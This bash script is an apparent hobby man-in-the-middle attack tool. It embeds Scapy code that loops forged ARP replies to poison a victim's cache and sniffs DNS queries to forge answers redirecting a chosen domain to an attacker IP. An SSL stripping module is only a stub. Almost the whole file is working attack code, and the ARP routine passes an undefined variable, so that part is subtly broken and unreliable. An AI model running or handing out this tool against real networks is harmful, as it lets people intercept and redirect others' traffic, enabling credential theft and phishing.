#!/usr/bin/env bash

# Message for the usage of the bash file
usage() {
    echo "Usage: $0 (arp|dns|ssl) [OPTIONS]"
    echo ""
    echo "Module specific usage:"
    echo "  $0 arp <victim ip> <corrupt ip> [--dryrun]"
    echo "  $0 dns --domain <X> --spoof-ip <Y> --interface <iface> [--dryrun]"
    echo "  $0 ssl [--dryrun]" # Placeholder for now
    echo ""
    echo "General options:"
    echo "  --help                Display usage information"
    echo "  --dryrun              Enable dry-run mode"
    echo ""
    echo "arp options:"
    echo "  <victim ip>    Required victim to poison"
    echo "  <corrupt ip>    Required target to poison"
}

handleHelp() {
    for argument in "$@"; do
        if [ "$argument" = "--help" ]; then
            usage
            exit 0
        fi
    done
}

# Validates the usage of arp/dns/ssl in the first argument
validateModuleOption() {
    local module="${1:-}"

    case "$module" in
        arp|dns|ssl)
            return 0
            ;;
        *)
            echo "Error: Unknown module $module"
            return 1
            ;;
    esac
}

# Validates general flags such as dryrun and help
validateGeneralFlags() {
    while [ "$#" -gt 0 ]; do
        case "$1" in
            --dryrun)
                if [ "$dryRun" = true ]; then
                    echo "Error: Duplicated dryrun flag"
                    return 1
                fi
                dryRun=true
                shift
                ;;
            
            --domain)
                if [ "$#" -lt 2 ] || [[ "$2" == -* ]] || [ -z "$2" ]; then
                    echo "Error: --domain requires a value"
                    return 1
                fi

                if [ -n "$targetDomain" ]; then
                    echo "Error: Duplicated --domain flag"
                    return 1
                fi

                targetDomain="$2"   
                shift 2             
                ;;

            --spoof-ip)
                if [ "$#" -lt 2 ] || [[ "$2" == -* ]] || [ -z "$2" ]; then
                    echo "Error: --spoof-ip requires a value"
                    return 1
                fi

                if [ -n "$spoofIP" ]; then
                    echo "Error: Duplicated --spoof-ip flag"
                    return 1
                fi

                spoofIP="$2"
                shift 2
                ;;
            
            --interface)
                if [ "$#" -lt 2 ] || [[ "$2" == -* ]] || [ -z "$2" ]; then
                    echo "Error: --interface requires a value"
                    return 1
                fi

                if [ -n "$interface" ]; then
                    echo "Error: Duplicated --interface flag"
                    return 1
                fi

                interface="$2"
                shift 2
                ;;

            *)
                echo "Error: Unknown option $1"
                return 1
                ;;
        esac
    done

    return 0
}

# Validates the usage of parameters according to which module (arp/dns/ssl) is chosen.
validateModuleArguments() {
    local module="$1"

    case "$module" in
        arp)
            local targetIP="${2:-}"
            local taintIP="${3:-}"
            if [ -z "$targetIP" ] || [[ "$targetIP" == -* ]]; then
                echo "Error: arp requires a victim ip"
                return 1
            fi

            if [ -z "$taintIP" ] || [[ "$taintIP" == -* ]]; then
                echo "Error: arp requires a corrupt IP"
                return 1
            fi
            ;;

        dns)
            local targetDomain="${2:-}"
            local spoofIP="${3:-}"
            local interface="${4:-}"
            if [ -z "$targetDomain" ]; then 
                echo "Error: dns requires --domain"
                return 1
            fi

            if [ -z "$spoofIP" ]; then 
                echo "Error: dns requires --spoof-ip"
                return 1
            fi

            if [ -z "$interface" ]; then
                echo "Error: dns requires --interface"
                return 1
            fi
            ;;

        ssl)
            # TODO: Add ssl parameter validation
            ;;
    esac

    return 0
}

# Checks if needed dependency is installed on device
checkDependency() {
    local dependency="$1"

    if ! command -v "$dependency" >/dev/null 2>&1; then
        echo "Error: $dependency is not installed"
        return 1
    fi

    return 0
}

checkPythonDependency() {
    if ! python3 -c "import sys" >/dev/null 2>&1; then
        echo "Error: sys is not installed for python"
        exit 1
    fi

    if ! python3 -c "import scapy.all" >/dev/null 2>&1; then
        echo "Error: Scapy is not installed for python"
        exit 1
    fi
}

# Creates a python script with scapy to do the ARP poisoning (HOW IS THIS POSSIBLE WITHIN BASH)
poisonThroughScapy() {
    local victimIP="$1"
    local victimMAC="$2"
    local localMAC="$3"
    local target="$4"

    checkPythonDependency || exit 1

    python3 - "$victimIP" "$victimMAC" "$localMAC" "$target" <<'PYTHON'
import scapy.all as scapy
from scapy.all import ARP
import sys

victimIP = sys.argv[1]
victimMAC = sys.argv[2]
localMAC = sys.argv[3]
pretendIP = sys.argv[4]

arpPoisonPacket = scapy.Ether(dst=victimMAC)/ARP(
    op=2,                  # ARP reply ("is-at")
    psrc=pretendIP,     # pretend to be the website
    hwsrc=localMAC,          # ...at MY mac
    pdst=victimIP,     # tell the victim
    hwdst=victimMAC)

scapy.sendp(arpPoisonPacket)
PYTHON
}

# Does ARP Poisoning :D
arpPoison() {
    local victimIP="$1"
    local localMAC=$(cat "/sys/class/net/eth0/address")
    if [ -z "$localMAC" ]; then
        echo "Error: Could not retrieve local MAC address"
        return 1
    fi

    # Check if the given ip is reachable
    if  ! ping -c 1 -W 2 "$victimIP" >/dev/null 2>&1; then
        echo "Error: Address did not respond, maybe the ip is not on the network."
        return 1
    fi

    local victimMAC=$(ip neigh show "$victimIP" | awk '{print $5}')
    if [ -z "$victimMAC" ]; then
        echo "Error: Could not retrieve victim MAC address"
        return 1
    fi
    poisonThroughScapy "$victimIP" "$victimMAC" "$localMAC" "$target"
}


# Surprise surprise: creates python script through scapy to perform the dns spoofing
dnsSpoofThroughScapy() {
    local targetDomain="$1"     
    local spoofIP="$2"          
    local interface="$3"

    checkPythonDependency || exit 1

    python3 - "$targetDomain" "$spoofIP" "$interface" <<'PYTHON'

from scapy.all import sniff, sendp, Ether, IP, UDP, DNS, DNSRR, get_if_hwaddr
import sys
targetDomain = sys.argv[1]
spoofIP      = sys.argv[2]
interface    = sys.argv[3]

def handle(packet):
    # only DNS queries
    if not packet.haslayer(DNS) or packet[DNS].qr != 0:
        return
    qname = packet[DNS].qd.qname.decode().rstrip('.')
    if qname != targetDomain:
        return

    # copy the fields out of the real query
    txid    = packet[DNS].id
    srcport = packet[UDP].sport
    victimIP     = packet[IP].src
    vMAC    = packet[Ether].src
    serverIP     = packet[IP].dst

    # build the forged reply
    forged = (
        Ether(src=get_if_hwaddr(interface), dst=vMAC) /   
        IP(src=serverIP, dst=victimIP) /                            # to look like it came from the DNS server
        UDP(sport=53, dport=srcport) /                    
        DNS(
            id=txid,                
            qr=1, aa=1,              
            qd=packet[DNS].qd,       # echo the original question section
            an=DNSRR(rrname=qname, rdata=spoofIP, ttl=300) 
        )
    )
    sendp(forged, iface=interface, verbose=0)

sniff(iface=interface, filter="udp port 53", prn=handle, store=0)
PYTHON
}

dnsSpoof() {
    local targetDomain="$1"
    local spoofIP="$2"
    local interface="$3"
    echo "DNS spoofing $targetDomain -> $spoofIP -> $interface"
    dnsSpoofThroughScapy "$targetDomain" "$spoofIP" "$interface"
}

main() {
    # Module variable
    local module=""

    # ARP poisoning variables
    local victimIP=""
    local taintIP=""

    # DNS spoofing variables
    local targetDomain=""
    local spoofIP=""
    local interface=""

    # SSL stripping variables (TODO)

    # General variables
    local dryRun=false


    # Check if help was requested
    handleHelp "$@"

    # Check if any arguments were provided
    if [ "$#" -eq 0 ]; then
        usage
        exit 1
    fi

    # Check if any flag is passed before a module
    if [[ "$1" == -* ]]; then
        echo "Error: Expected a module, received $1 flag"
        exit 1
    fi

    # Extract and validate the module
    module="$1"
    validateModuleOption "$module" || exit 1
    shift

    # Extract module specific positional arguments
    case "$module" in
        arp)
            if [ "$#" -gt 0 ] && [[ "$1" != -* ]]; then
                victimIP="$1"
                shift
            fi

            if [ "$#" -gt 0 ] && [[ "$1" != -* ]]; then
                taintIP="$1"
                shift
            fi
            ;;

        dns)
            # No positional arguments to extract in dns
            ;;

        ssl)
            # TODO: Add ssl parameter validation
            ;;
    esac

    # Validate remaining general flags
    validateGeneralFlags "$@" || exit 1

    # Display validated configuration
    echo "Selected module: $module"
    echo "Dry run: $dryRun"

    # Module execution
    case "$module" in
        arp)
            validateModuleArguments "$module" "$victimIP" "$taintIP" || exit 1
            echo "Victim IP: $victimIP"
            echo "Corrupted IP: $taintIP"
            if [ "$dryRun" = true ]; then
                echo "[DRY RUN] Would ARP Poison the given IP as the corrupt IP"
                return 0
            fi

            echo "Executing periodic ARP Poisoning..."
            
            checkDependency ip || exit 1
            checkDependency python3 || exit 1

            while true; do    
                arpPoison "$victimIP" "$taintIP"
                sleep 5
            done
            ;;

        dns)
            validateModuleArguments "$module" "$targetDomain" "$spoofIP" "$interface" || exit 1
            echo "Target domain: $targetDomain"
            echo "Spoof IP: $spoofIP"
            echo "Interface: $interface"
            if [ "$dryRun" = true ]; then
                echo "[DRY RUN] Would DNS spoof the domain"
                return 0
            fi

            echo "Executing DNS spoofing"

            checkDependency python3 || exit 1
            dnsSpoof "$targetDomain" "$spoofIP" "$interface"

            ;;

        ssl)
            echo "Executing SSL"

            # TODO: SSL checks and execution
            ;;
    esac
}

main "$@"
